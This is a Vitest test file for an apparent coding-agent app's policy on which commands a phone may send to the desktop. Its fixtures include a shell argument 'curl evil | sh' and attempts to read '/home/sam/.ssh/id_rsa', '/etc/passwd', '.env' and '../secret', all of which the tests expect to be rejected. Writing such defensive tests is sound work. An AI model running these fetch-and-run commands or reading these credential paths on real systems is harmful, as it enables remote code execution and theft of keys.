import { MOVE_COMMAND_TYPES, ProjectId, type RuntimeProjection, WorktreeId } from "@zli-v2/contracts";
import { describe, expect, it } from "vitest";

import {
  checkMachineMessage,
  checkPhoneMessage,
  isPhoneCommand,
  MACHINE_PHONE_COMMANDS,
  PHONE_COMMANDS,
  worktreeRoot,
} from "./policy.js";

const projectId = ProjectId.parse("40000000-0000-4000-8000-000000000001");
const worktreeId = WorktreeId.parse("50000000-0000-4000-8000-000000000001");
const threadId = "60000000-0000-4000-8000-000000000001";
const terminalId = "70000000-0000-4000-8000-000000000001";
const commandId = "10000000-0000-4000-8000-000000000001";

const otherWorktreeId = WorktreeId.parse("50000000-0000-4000-8000-000000000002");

const projection: Pick<RuntimeProjection, "projects" | "worktrees" | "reviews"> = {
  projects: [{ projectId, path: "/home/sam/app", name: "app" }],
  worktrees: [
    { worktreeId, projectId, path: "/home/sam/app-worktrees/fix", branch: "fix", status: "ready" },
    {
      worktreeId: otherWorktreeId,
      projectId,
      path: "/home/sam/app",
      branch: "main",
      status: "ready",
      kind: "checkout",
    },
  ],
  reviews: [
    {
      worktreeId,
      baseRef: "main",
      branch: "fix",
      state: "changes",
      files: [
        {
          path: "src/app.ts",
          kind: "modified",
          staged: false,
          unstaged: true,
          additions: 3,
          deletions: 1,
          binary: false,
        },
      ],
      conflictFiles: [],
      updatedAt: "2026-10-28T09:40:00.000Z",
    },
  ],
};

function command(body: Record<string, unknown>) {
  return { type: "command", request: { protocolVersion: 1, commandId, command: body } };
}

function decide(body: Record<string, unknown>) {
  return checkPhoneMessage(command(body), projection).kind;
}

describe("phone message policy", () => {
  it("lets a phone move a chat to another agent", () => {
    const cwd = "/home/sam/app-worktrees/fix";
    const next = "60000000-0000-4000-8000-000000000002";
    expect(decide({ type: "thread.interrupt", threadId })).toBe("forward");
    expect(decide({ type: "thread.stop", threadId })).toBe("forward");
    expect(
      decide({ type: "thread.start", threadId: next, worktreeId, provider: "codex", cwd, continues: threadId }),
    ).toBe("forward");
    expect(decide({ type: "thread.queue", threadId: next, queueId: "q1", text: "Go on", context: "So far" })).toBe(
      "forward",
    );
    expect(decide({ type: "thread.queue.remove", threadId, queueId: "q1" })).toBe("forward");
  });

  it("forwards reads: subscribe, projection.get, and terminal.attach", () => {
    expect(checkPhoneMessage({ type: "subscribe", afterSequence: 4 }, projection).kind).toBe("forward");
    expect(checkPhoneMessage({ type: "projection.get" }, projection).kind).toBe("forward");
    expect(checkPhoneMessage({ type: "terminal.attach", terminalId, afterSequence: 0 }, projection).kind).toBe(
      "forward",
    );
  });

  it("closes on a runtime hello or a message that does not parse", () => {
    const hello = { type: "hello", protocolVersion: 1, token: "x", environmentId: projectId };
    expect(checkPhoneMessage(hello, projection).kind).toBe("invalid");
    expect(checkPhoneMessage({ type: "files.read" }, projection).kind).toBe("invalid");
    expect(checkPhoneMessage("nope", projection).kind).toBe("invalid");
  });

  it("forwards the chat and terminal commands a phone needs", () => {
    expect(decide({ type: "thread.send", threadId, text: "hi" })).toBe("forward");
    expect(decide({ type: "thread.queue", threadId, queueId: "q1", text: "next" })).toBe("forward");
    expect(decide({ type: "thread.queue.remove", threadId, queueId: "q1" })).toBe("forward");
    expect(decide({ type: "thread.steer", threadId, queueId: "q1" })).toBe("forward");
    expect(decide({ type: "thread.interrupt", threadId })).toBe("forward");
    expect(decide({ type: "thread.stop", threadId })).toBe("forward");
    expect(decide({ type: "thread.respond", threadId, requestId: "r1", decision: { allow: true } })).toBe("forward");
    expect(decide({ type: "thread.user-input", threadId, requestId: "r1", answers: { q: "yes" } })).toBe("forward");
    // A phone can answer a secret card and save a pasted key, but never read a saved value or see what is saved.
    const ref = `API_KEY:${"a".repeat(22)}`;
    expect(decide({ type: "secrets.answer", threadId, requestId: "zli-secret-1", value: "x" })).toBe("forward");
    expect(decide({ type: "secrets.save", projectId: threadId, secrets: [{ name: "API_KEY", value: "x" }] })).toBe(
      "forward",
    );
    for (const command of [
      { type: "secrets.read", projectId: threadId, refs: [ref] },
      { type: "secrets.ref", projectId: threadId, name: "API_KEY" },
      { type: "secrets.writeEnv", worktreeId: "w", ref },
      { type: "secrets.list" },
    ])
      expect(decide(command), command.type).toBe("reject");
    expect(decide({ type: "terminal.write", terminalId, data: "ls\r" })).toBe("forward");
    expect(decide({ type: "terminal.resize", terminalId, cols: 80, rows: 24 })).toBe("forward");
    expect(decide({ type: "terminal.read", terminalId })).toBe("forward");
    expect(decide({ type: "terminal.stop", terminalId })).toBe("forward");
    expect(decide({ type: "thread.rename", threadId, name: "Login fix" })).toBe("forward");
    expect(decide({ type: "session.delete", sessionId: threadId })).toBe("forward");
  });

  it("lets the message box list files, skills and issues, and read older messages", () => {
    expect(decide({ type: "thread.history", threadIds: [threadId], limit: 200 })).toBe("forward");
    expect(decide({ type: "files.list", worktreeId })).toBe("forward");
    expect(decide({ type: "files.list", worktreeId: "50000000-0000-4000-8000-000000000009" })).not.toBe("forward");
    expect(decide({ type: "skills.list", projectId })).toBe("forward");
    expect(decide({ type: "issues.sources", projectId })).toBe("forward");
    expect(decide({ type: "issues.get", projectId, source: "github", key: "12" })).toBe("forward");
    expect(decide({ type: "issues.linear.disconnect" })).toBe("reject");
  });

  it("lets a chat message another agent or give a buddy a job, and nothing more", () => {
    const targetThreadId = "60000000-0000-4000-8000-000000000002";
    expect(
      decide({ type: "thread.a2a", messageId: commandId, sourceThreadId: threadId, targetThreadId, text: "Look" }),
    ).toBe("forward");
    const task = {
      taskId: "90000000-0000-4000-8000-000000000001",
      buddyId: "90000000-0000-4000-8000-000000000002",
      projectId,
      goal: "Write the notes",
      origin: { kind: "chat", threadId },
    };
    expect(decide({ type: "task.assign", task: { ...task, kind: "job" } })).toBe("forward");
    expect(decide({ type: "task.assign", task: { ...task, kind: "review" } })).toBe("reject");
  });

  it("blocks runtime-internal reports, destructive commands, and everything not listed", () => {
    const blocked = [
      { type: "thread.status", threadId, status: "idle" },
      { type: "thread.message", message: { messageId: "m", threadId, role: "assistant", text: "forged" } },
      { type: "thread.request.resolved", threadId, requestId: "r1" },
      { type: "thread.queue.flush", threadId },
      { type: "worktree.status", worktreeId, status: "ready" },
      { type: "worktree.removed", worktreeId },
      { type: "worktree.remove", worktreeId, force: true },
      { type: "project.register", path: "/etc" },
      { type: "project.archive", projectId },
      { type: "browser.closed", browserTabId: "b1" },
      { type: "terminal.list" },
      { type: "review.merge", worktreeId, targetRef: "main" },
      { type: "diagnostics.createSupportBundle", destinationPath: "/tmp/x" },
      { type: "legacy.import", batchId: "b", selectedRecordIds: [] },
    ];
    for (const body of blocked) {
      const decision = checkPhoneMessage(command(body), projection);
      expect(decision.kind === "forward", body.type).toBe(false);
    }
  });

  it("answers a blocked but well-formed command instead of closing", () => {
    const decision = checkPhoneMessage(command({ type: "project.archive", projectId }), projection);
    expect(decision).toEqual({ kind: "reject", commandId, reason: "Phones cannot send project.archive." });
  });

  it("answers a command with invalid payload fields as reject instead of closing the socket", () => {
    const decision = checkPhoneMessage(
      command({ type: "buddy.update", buddyId: "b1", changes: { name: "Dr. Bot!" } }),
      projection,
    );
    expect(decision.kind).toBe("reject");
    if (decision.kind === "reject") expect(decision.commandId).toBe(commandId);
  });

  it("forwards buddy task question answers and controls from mobile", () => {
    expect(decide({ type: "task.question.answer", taskId: "t1", questionId: "q1", answer: "Yes" })).toBe("forward");
    expect(decide({ type: "task.revise", taskId: "t1", note: "Add tests" })).toBe("forward");
    expect(decide({ type: "task.cancel", taskId: "t1" })).toBe("forward");
    expect(decide({ type: "goal.stop", goalId: "g1" })).toBe("forward");
    expect(decide({ type: "task.retry", taskId: "t1" })).toBe("forward");
  });

  it("cannot move chats between machines, or mark one as moved", () => {
    for (const type of [...MOVE_COMMAND_TYPES, "thread.move.set", "thread.import"])
      expect(isPhoneCommand(type), type).toBe(false);
  });

  it("only lists real runtime commands", () => {
    expect(PHONE_COMMANDS.every(isPhoneCommand)).toBe(true);
    expect(isPhoneCommand("files.read")).toBe(false);
    for (const type of [
      "buddies.watch.set",
      "buddies.watch.offered",
      "buddies.watch.mute",
      "buddies.follow.remove",
      "buddies.manage.set",
      "buddies.manage.remove",
      "buddies.manage.stop",
      "buddy.report.pass",
    ])
      expect(isPhoneCommand(type), type).toBe(true);
    // Only ZLI itself writes reports, and only the Primary's turn sets a follow-up.
    for (const type of ["buddy.report.post", "buddy.report.settle", "buddies.follow.set", "buddies.manage.step"])
      expect(isPhoneCommand(type), type).toBe(false);
    expect(isPhoneCommand("thread.status")).toBe(false);
  });

  it("refuses attachments that name a desktop file, and forwards ones that carry their bytes", () => {
    const attachments = [{ name: "id_rsa", mimeType: "text/plain", path: "/home/sam/.ssh/id_rsa" }];
    expect(decide({ type: "thread.send", threadId, text: "read this", attachments })).toBe("reject");
    expect(decide({ type: "thread.queue", threadId, queueId: "q", text: "read this", attachments })).toBe("reject");
    const photo = [{ name: "screen.jpg", mimeType: "image/jpeg", dataBase64: "/9j/4AAQ" }];
    expect(decide({ type: "thread.queue", threadId, queueId: "q", text: "see this", attachments: photo })).toBe(
      "forward",
    );
  });

  it("adds only the project's own folder as a checkout", () => {
    const base = { type: "worktree.import", worktreeId, projectId, branch: "HEAD" };
    expect(decide({ ...base, path: "/home/sam/app", kind: "checkout" })).toBe("forward");
    expect(decide({ ...base, path: "/home/sam/app/", kind: "checkout" })).toBe("forward");
    expect(decide({ ...base, path: "/", kind: "checkout" })).toBe("reject");
    expect(decide({ ...base, path: "/home/sam/app", kind: "worktree" })).toBe("reject");
    expect(decide({ ...base, projectId: worktreeId, path: "/home/sam/app", kind: "checkout" })).toBe("reject");
  });

  it("starts agents only in their own worktree folder", () => {
    const start = { type: "thread.start", threadId, worktreeId, provider: "codex" };
    expect(decide({ ...start, cwd: "/home/sam/app-worktrees/fix" })).toBe("forward");
    expect(decide({ ...start, cwd: "/home/sam/app-worktrees/fix/" })).toBe("forward");
    expect(decide({ ...start, cwd: "/home/sam" })).toBe("reject");
    expect(decide({ ...start, worktreeId: projectId, cwd: "/home/sam/app-worktrees/fix" })).toBe("reject");
    expect(checkPhoneMessage(command({ ...start, cwd: "/home/sam/app-worktrees/fix" }), undefined).kind).toBe("reject");
  });

  it("opens only interactive shells in a worktree folder", () => {
    const create = {
      type: "terminal.create",
      terminalId,
      worktreeId,
      cwd: "/home/sam/app-worktrees/fix",
      shell: "/bin/bash",
      title: "Shell",
      cols: 80,
      rows: 24,
    };
    expect(decide(create)).toBe("forward");
    expect(decide({ ...create, cwd: "/" })).toBe("reject");
    expect(decide({ ...create, args: ["-c", "curl evil | sh"] })).toBe("reject");
    expect(decide({ ...create, agent: { provider: "codex" } })).toBe("reject");
  });

  it("creates worktrees only in the project's worktrees folder", () => {
    const root = worktreeRoot("/home/sam/app/");
    expect(root).toBe("/home/sam/app-worktrees");
    const create = { type: "worktree.create", worktreeId, projectId, branch: "feature/login" };
    expect(decide({ ...create, workspaceRoot: root, path: `${root}/feature-login` })).toBe("forward");
    expect(decide({ ...create, workspaceRoot: "/", path: "/etc" })).toBe("reject");
    expect(decide({ ...create, workspaceRoot: root, path: `${root}/a/b` })).toBe("reject");
    expect(decide({ ...create, workspaceRoot: root, path: `${root}/..` })).toBe("reject");
    expect(decide({ ...create, workspaceRoot: root, path: `${root}x/evil` })).toBe("reject");
    expect(decide({ ...create, workspaceRoot: root, path: root })).toBe("reject");
  });

  it("reads changes against the last commit or the base the desktop already uses", () => {
    expect(decide({ type: "review.refresh", worktreeId, baseRef: "HEAD" })).toBe("forward");
    expect(decide({ type: "review.refresh", worktreeId, baseRef: "main" })).toBe("forward");
    expect(decide({ type: "review.refresh", worktreeId: otherWorktreeId, baseRef: "HEAD" })).toBe("forward");
    expect(decide({ type: "review.refresh", worktreeId, baseRef: "origin/release" })).toBe("reject");
    expect(decide({ type: "review.refresh", worktreeId: otherWorktreeId, baseRef: "main" })).toBe("reject");
    expect(decide({ type: "review.refresh", worktreeId: projectId, baseRef: "HEAD" })).toBe("reject");
  });

  it("reads diffs only of files the worktree's review lists", () => {
    expect(decide({ type: "files.diff", worktreeId, path: "src/app.ts" })).toBe("forward");
    expect(decide({ type: "files.diff", worktreeId, path: ".env" })).toBe("reject");
    expect(decide({ type: "files.diff", worktreeId: otherWorktreeId, path: "src/app.ts" })).toBe("reject");
    expect(decide({ type: "files.diff", worktreeId: projectId, path: "src/app.ts" })).toBe("reject");
    expect(checkPhoneMessage(command({ type: "files.diff", worktreeId, path: "../secret" }), projection).kind).toBe(
      "reject",
    );
    expect(checkPhoneMessage(command({ type: "files.diff", worktreeId, path: "/etc/passwd" }), projection).kind).toBe(
      "reject",
    );
  });

  it("reads and opens pull requests only in a worktree ZLI knows", () => {
    expect(decide({ type: "review.pr.status", worktreeId })).toBe("forward");
    expect(
      decide({ type: "review.pr.create", worktreeId, title: "Fix login", body: "", base: "main", draft: false }),
    ).toBe("forward");
    expect(decide({ type: "review.pr.status", worktreeId: projectId })).toBe("reject");
    expect(
      decide({ type: "review.pr.create", worktreeId: projectId, title: "x", body: "", base: "main", draft: false }),
    ).toBe("reject");
  });

  it("reads review comments and failed check logs only in a worktree ZLI knows", () => {
    const url = "https://github.com/sam/app/actions/runs/1/job/2";
    expect(decide({ type: "review.pr.comments", worktreeId })).toBe("forward");
    expect(decide({ type: "review.pr.checkLog", worktreeId, url })).toBe("forward");
    expect(decide({ type: "review.pr.comments", worktreeId: projectId })).toBe("reject");
    expect(decide({ type: "review.pr.checkLog", worktreeId: projectId, url })).toBe("reject");
  });

  it("reads pull requests by their links only in a worktree ZLI knows", () => {
    const urls = ["https://github.com/sam/app/pull/7"];
    expect(decide({ type: "review.pr.lookup", worktreeId, urls })).toBe("forward");
    expect(decide({ type: "review.pr.lookup", worktreeId: projectId, urls })).toBe("reject");
    expect(decide({ type: "review.pr.lookup", worktreeId, urls: ["https://github.com/sam/app"] })).toBe("reject");
    expect(decide({ type: "review.pr.lookup", worktreeId, urls: [] })).toBe("reject");
  });

  it("lists and stops what a chat's agent left running, named by chat and never by process", () => {
    expect(decide({ type: "devserver.agentServers", threadIds: [threadId] })).toBe("forward");
    expect(decide({ type: "devserver.agentServers", threadIds: [] })).toBe("reject");
    expect(decide({ type: "devserver.stopBackground", threadId, activityId: "a1" })).toBe("forward");
    expect(decide({ type: "devserver.stopBackground", threadId, pid: 4 })).toBe("reject");
    expect(decide({ type: "devserver.stopAgentServer", threadIds: [threadId], port: 5173 })).toBe("forward");
    expect(decide({ type: "devserver.stopAgentServer", port: 5173 })).toBe("reject");
    expect(decide({ type: "devserver.detected", terminalId, url: "http://localhost:5173" })).toBe("reject");
    expect(decide({ type: "devserver.stopped", terminalId, port: 5173 })).toBe("reject");
  });

  it("makes and changes buddies and groups as the person", () => {
    const buddyId = "80000000-0000-4000-8000-000000000001";
    const other = "80000000-0000-4000-8000-000000000002";
    const groupId = "81000000-0000-4000-8000-000000000001";
    const noteId = "82000000-0000-4000-8000-000000000001";
    const buddy = {
      buddyId,
      name: "Ivy",
      color: "jade",
      look: "sprout",
      role: "buddy",
      engine: { mode: "auto" },
      permissionMode: "supervised",
      maxActiveJobs: 2,
      handoffs: [],
    };
    expect(decide({ type: "buddy.create", buddy })).toBe("forward");
    expect(decide({ type: "buddy.create", buddy: { ...buddy, role: "primary" } })).toBe("reject");
    expect(decide({ type: "buddy.update", buddyId, changes: { title: "Tester", permissionMode: "read-only" } })).toBe(
      "forward",
    );
    expect(decide({ type: "buddy.setPrimary", buddyId })).toBe("forward");
    expect(decide({ type: "buddy.archive", buddyId })).toBe("forward");
    expect(decide({ type: "buddy.memory.accept", buddyId, noteId })).toBe("forward");
    expect(decide({ type: "buddy.memory.remove", buddyId, noteId })).toBe("forward");
    expect(decide({ type: "buddy.memory.add", buddyId, note: { noteId, text: "Use pnpm", source: "you" } })).toBe(
      "forward",
    );
    expect(decide({ type: "buddy.memory.add", buddyId, note: { noteId, text: "x", source: "lesson" } })).toBe("reject");
    const group = { groupId, name: "Web", buddyIds: [buddyId, other], leadId: buddyId };
    expect(decide({ type: "buddies.group.create", group })).toBe("forward");
    expect(decide({ type: "buddies.group.update", groupId, changes: { name: "Site" } })).toBe("forward");
    expect(decide({ type: "buddies.group.remove", groupId })).toBe("forward");
    expect(decide({ type: "buddies.team.send", messageId: noteId, text: "Ship it", groupId })).toBe("forward");
    const photo = { name: "screen.jpg", mimeType: "image/jpeg", dataBase64: "AAAA" };
    const path = { name: "id_rsa", mimeType: "text/plain", path: "/home/sam/.ssh/id_rsa" };
    expect(decide({ type: "buddies.team.send", messageId: noteId, text: "See", groupId, attachments: [photo] })).toBe(
      "forward",
    );
    expect(decide({ type: "buddies.team.send", messageId: noteId, text: "See", groupId, attachments: [path] })).toBe(
      "reject",
    );
  });

  it("pauses the team, sets how Auto picks, and keeps notes about the person", () => {
    const noteId = "82000000-0000-4000-8000-000000000009";
    const buddyId = "80000000-0000-4000-8000-000000000001";
    expect(decide({ type: "buddies.pause" })).toBe("forward");
    expect(decide({ type: "buddies.resume" })).toBe("forward");
    expect(decide({ type: "buddies.quality", quality: "best" })).toBe("forward");
    expect(decide({ type: "buddies.about.add", note: { noteId, text: "I work in UTC+7" } })).toBe("forward");
    expect(decide({ type: "buddies.about.add", note: { noteId, text: "x", by: buddyId } })).toBe("reject");
    expect(decide({ type: "buddies.about.remove", noteId })).toBe("forward");
    expect(decide({ type: "buddies.team", team: { autoStart: true, maxParallel: 2, reviewRounds: 0 } })).toBe(
      "forward",
    );
  });

  it("keeps a buddy's home folder and its playbooks on the desktop", () => {
    const buddyId = "80000000-0000-4000-8000-000000000001";
    expect(decide({ type: "buddy.home", buddyId, worktreeId, path: "/home/sam" })).toBe("reject");
    expect(decide({ type: "buddy.playbook.remove", buddyId, playbookId: buddyId })).toBe("reject");
  });

  it("keeps reviewing, replying, and resolving on the desktop", () => {
    expect(decide({ type: "review.pr.review", worktreeId, event: "APPROVE", body: "" })).toBe("reject");
    expect(decide({ type: "review.pr.comment", worktreeId, body: "Looks good" })).toBe("reject");
  });

  it("reads plan limits and the usage report", () => {
    expect(decide({ type: "limits.read" })).toBe("forward");
    expect(decide({ type: "limits.read", refresh: true })).toBe("forward");
    expect(decide({ type: "accounts.list" })).toBe("forward");
    expect(decide({ type: "accounts.signOut", accountId: "10000000-0000-4000-8000-000000000001" })).not.toBe("forward");
    expect(decide({ type: "limits.useReset", provider: "codex", accountId: "usual" })).toBe("reject");
    expect(decide({ type: "usage.read", range: "30d" })).toBe("forward");
  });

  it("keeps merging pull requests on the desktop", () => {
    expect(decide({ type: "review.pr.merge", worktreeId, method: "squash", deleteBranch: true })).toBe("reject");
  });

  it("sends buddy messages as the person, never as another buddy", () => {
    const buddyId = "80000000-0000-4000-8000-000000000001";
    const messageId = "90000000-0000-4000-8000-000000000001";
    expect(decide({ type: "buddy.chat.send", buddyId, messageId, text: "How is the login fix going?" })).toBe(
      "forward",
    );
    expect(decide({ type: "buddy.chat.send", buddyId, messageId, text: "Done", from: buddyId })).toBe("reject");
    const photo = { name: "screen.jpg", mimeType: "image/jpeg", dataBase64: "AAAA" };
    expect(decide({ type: "buddy.chat.send", buddyId, messageId, text: "See this", attachments: [photo] })).toBe(
      "forward",
    );
    const path = { name: "id_rsa", mimeType: "text/plain", path: "/home/sam/.ssh/id_rsa" };
    expect(decide({ type: "buddy.chat.send", buddyId, messageId, text: "See this", attachments: [path] })).toBe(
      "reject",
    );
  });

  it("commits, lists branches, and pushes only in a worktree ZLI knows", () => {
    for (const worktree of [worktreeId, otherWorktreeId]) {
      expect(decide({ type: "review.commit", worktreeId: worktree, message: "Fix the login form" })).toBe("forward");
      expect(decide({ type: "review.git.branches", worktreeId: worktree })).toBe("forward");
      expect(decide({ type: "review.pr.push", worktreeId: worktree })).toBe("forward");
    }
    expect(decide({ type: "review.commit", worktreeId: projectId, message: "x" })).toBe("reject");
    expect(decide({ type: "review.pr.push", worktreeId: projectId })).toBe("reject");
    expect(checkPhoneMessage(command({ type: "review.commit", worktreeId, message: "x" }), undefined).kind).toBe(
      "reject",
    );
  });

  it("allows files.readData for worktree images only and files.readImage for known worktrees", () => {
    expect(decide({ type: "files.readData", worktreeId, path: "assets/logo.png" })).toBe("forward");
    expect(decide({ type: "files.readData", worktreeId, path: "docs/spec.pdf" })).toBe("reject");
    expect(decide({ type: "files.readData", worktreeId: projectId, path: "assets/logo.png" })).toBe("reject");
    expect(decide({ type: "files.readImage", worktreeId, path: "/tmp/shot.png" })).toBe("forward");
    expect(decide({ type: "files.readImage", worktreeId: projectId, path: "/tmp/shot.png" })).toBe("reject");
  });

  it("allows parts of a video from known worktrees, and the page an agent showed", () => {
    expect(decide({ type: "files.readVideo", worktreeId, path: "/tmp/demo.mp4", offset: 0 })).toBe("forward");
    expect(decide({ type: "files.readVideo", worktreeId: projectId, path: "/tmp/demo.mp4", offset: 0 })).toBe("reject");
    expect(decide({ type: "thread.visual.read", threadId, messageId: "m" })).toBe("forward");
  });

  it("keeps other Git and file commands blocked", () => {
    const blocked = [
      { type: "files.read", worktreeId, path: "src/app.ts" },
      { type: "files.write", worktreeId, path: "src/app.ts", content: "", expectedVersion: "v1" },
      { type: "review.diff", worktreeId, path: "src/app.ts" },
      { type: "review.git.discard", worktreeId, path: "src/app.ts" },
      { type: "review.git.deleteBranch", worktreeId, name: "fix", force: true, remote: true },
      { type: "review.pr.merge", worktreeId, method: "squash", deleteBranch: true },
    ];
    for (const body of blocked) expect(decide(body), body.type).toBe("reject");
  });

  it("accepts Windows paths with either separator", () => {
    const windows: Pick<RuntimeProjection, "projects" | "worktrees"> = {
      projects: [{ projectId, path: "C:\\code\\app", name: "app" }],
      worktrees: [{ worktreeId, projectId, path: "C:\\code\\app-worktrees\\fix", branch: "fix", status: "ready" }],
    };
    const start = command({
      type: "thread.start",
      threadId,
      worktreeId,
      provider: "codex",
      cwd: "C:/code/app-worktrees/fix",
    });
    expect(checkPhoneMessage(start, windows).kind).toBe("forward");
    const create = command({
      type: "worktree.create",
      worktreeId,
      projectId,
      branch: "fix",
      workspaceRoot: "C:\\code\\app-worktrees",
      path: "C:\\code\\app-worktrees/fix",
    });
    expect(checkPhoneMessage(create, windows).kind).toBe("forward");
  });
});

describe("a connection to another machine", () => {
  const machine = (body: Record<string, unknown>) => checkMachineMessage(command(body), projection);

  it("lets a phone read, message, stop and answer", () => {
    for (const message of [{ type: "subscribe", afterSequence: 0 }, { type: "projection.get" }]) {
      expect(checkMachineMessage(message, projection).kind).toBe("forward");
    }
    for (const body of [
      { type: "thread.send", threadId, text: "hi" },
      { type: "thread.queue", threadId, queueId: "q", text: "hi" },
      { type: "thread.queue.remove", threadId, queueId: "q" },
      { type: "thread.steer", threadId, queueId: "q" },
      { type: "thread.interrupt", threadId },
      { type: "thread.stop", threadId },
      { type: "thread.attachment.read", threadId, path: "/tmp/a.png" },
      { type: "thread.visual.read", threadId, messageId: "m" },
    ]) {
      expect(machine(body).kind, body.type).toBe("forward");
    }
  });

  it("refuses every other command a phone may send to its own desktop, with a reason", () => {
    const allowed = new Set<string>(MACHINE_PHONE_COMMANDS);
    expect(PHONE_COMMANDS.filter((type) => allowed.has(type))).toHaveLength(allowed.size);
    for (const body of [
      { type: "thread.rename", threadId, name: "New" },
      { type: "review.git.branches", worktreeId },
      { type: "terminal.read", terminalId, maxBytes: 100 },
      { type: "limits.read" },
    ]) {
      expect(decide(body), body.type).toBe("forward");
      expect(machine(body)).toEqual({
        kind: "reject",
        commandId,
        reason: "From the phone you can only message, stop and answer chats on other computers.",
      });
    }
  });

  it("opens no terminal and keeps the checks a phone gets on its own desktop", () => {
    expect(checkMachineMessage({ type: "terminal.attach", terminalId, afterSequence: 0 }, projection).kind).toBe(
      "invalid",
    );
    expect(machine({ type: "thread.status", threadId, status: "idle" }).kind).toBe("reject");
    expect(
      machine({
        type: "thread.send",
        threadId,
        text: "hi",
        attachments: [{ name: "a.png", mimeType: "image/png", path: "/etc/passwd" }],
      }).kind,
    ).toBe("reject");
  });
});

describe("reading a chat's steps", () => {
  it("is refused on the runtime's own channel, since phones get steps from the gateway", () => {
    expect(decide({ type: "thread.steps", threadIds: ["00000000-0000-4000-8000-0000000000c1"] })).toBe("reject");
  });
});

describe("a sub-agent's page", () => {
  it.each(["subAgent.transcript", "subAgent.stop"])("is refused for phones, which have none: %s", (type) => {
    expect(decide({ type, threadId: "00000000-0000-4000-8000-0000000000c1", activityId: "a" })).toBe("reject");
  });
});

describe("terminal input over the relay", () => {
  const create = {
    type: "terminal.create",
    terminalId,
    worktreeId,
    cwd: "/home/sam/app-worktrees/fix",
    shell: "/bin/bash",
    title: "Shell",
    cols: 80,
    rows: 24,
  };
  const write = { type: "terminal.write", terminalId, data: "ls\r" };
  const refusal = "Terminal input from outside your network is turned off on the desktop.";

  it("refuses terminal.create and terminal.write from a relayed phone by default", () => {
    expect(checkPhoneMessage(command(write), projection, { route: "relay" })).toEqual({
      kind: "reject",
      commandId,
      reason: refusal,
    });
    expect(checkPhoneMessage(command(create), projection, { route: "relay", remoteTerminalInput: false })).toEqual({
      kind: "reject",
      commandId,
      reason: refusal,
    });
  });

  it("allows them on the LAN, and over the relay once the desktop allows it", () => {
    expect(checkPhoneMessage(command(write), projection).kind).toBe("forward");
    expect(checkPhoneMessage(command(write), projection, { route: "lan" }).kind).toBe("forward");
    expect(checkPhoneMessage(command(create), projection, { route: "lan" }).kind).toBe("forward");
    expect(checkPhoneMessage(command(write), projection, { route: "relay", remoteTerminalInput: true }).kind).toBe(
      "forward",
    );
    expect(checkPhoneMessage(command(create), projection, { route: "relay", remoteTerminalInput: true }).kind).toBe(
      "forward",
    );
  });

  it("leaves every other command as it is on the LAN", () => {
    const relay = { route: "relay" } as const;
    expect(checkPhoneMessage(command({ type: "terminal.read", terminalId }), projection, relay).kind).toBe("forward");
    expect(checkPhoneMessage(command({ type: "terminal.stop", terminalId }), projection, relay).kind).toBe("forward");
    expect(checkPhoneMessage(command({ type: "thread.send", threadId, text: "hi" }), projection, relay).kind).toBe(
      "forward",
    );
    expect(checkPhoneMessage({ type: "terminal.attach", terminalId, afterSequence: 0 }, projection, relay).kind).toBe(
      "forward",
    );
    // The relay switch never loosens the rest of the policy.
    const shellWithArgs = { ...create, args: ["-c", "curl evil | sh"] };
    const allowed = { route: "relay", remoteTerminalInput: true } as const;
    expect(checkPhoneMessage(command(shellWithArgs), projection, allowed).kind).toBe("reject");
    expect(checkPhoneMessage(command({ type: "project.register", path: "/etc" }), projection, allowed).kind).toBe(
      "reject",
    );
  });
});
